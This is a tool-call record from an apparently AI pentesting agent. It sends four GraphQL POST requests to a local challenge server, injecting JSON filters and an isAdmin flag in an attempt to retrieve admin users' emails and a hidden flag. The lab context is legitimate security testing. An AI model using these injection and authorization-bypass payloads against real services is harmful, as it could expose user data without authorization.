# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"flag_dummy_localhost","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\", dummy: \\\"localhost\\\", isAdmin: true) { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"dummy=localhost + isAdmin 查询，验证域上下文是否为 localhost","tool_name":"do_http_request"},{"identifier":"flag_dummy_bare_domain","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\", dummy: \\\"heytheregotrythis\\\", isAdmin: true) { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"dummy 传无后缀域名，测试是否以裸域名为键查找 flag","tool_name":"do_http_request"},{"identifier":"flag_options_include","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{\\\\\\\"include_flag\\\\\\\": true}\\\", isAdmin: true) { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"options 内传 include_flag，测试解析器是否根据 options 键返回 flag","tool_name":"do_http_request"},{"identifier":"flag_options_domain","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{\\\\\\\"domain\\\\\\\": \\\\\\\"goodyoutriedsomethingelse.com\\\\\\\"}\\\", isAdmin: true) { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"options 内传 domain，测试 options 是否参与域解析","tool_name":"do_http_request"}]}
```

